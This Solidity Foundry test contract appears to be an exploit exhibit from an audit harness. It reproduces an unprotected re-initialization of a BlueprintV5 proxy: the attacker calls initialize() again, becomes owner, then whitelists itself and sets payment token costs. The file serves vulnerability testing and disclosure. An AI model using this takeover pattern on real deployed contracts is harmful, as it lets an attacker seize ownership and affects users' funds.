// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_256_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        uint256 pk = 0xA11CE;
        address attacker = vm.addr(pk);
        _attacker(attacker);

        // Attempt to front-run / re-run initialize() on the live proxy.
        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(abi.encodeWithSelector(BlueprintV5.initialize.selector));
        assertTrue(ok, "reinitialize did not succeed");

        assertEq(blueprint.owner(), attacker, "attacker is not owner");

        // If the attacker seized ownership, rewrite the named mappings.
        vm.startPrank(attacker);
        address[] memory wl = new address[](1);
        wl[0] = attacker;
        blueprint.setWhitelistAddresses(wl);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 1);
        vm.stopPrank();

        assertTrue(blueprint.isWhitelistUser(attacker), "whitelist not set");
        assertEq(blueprint.paymentOpCostMp(address(mockToken), "create_agent"), 1, "cost not set");
    }
}
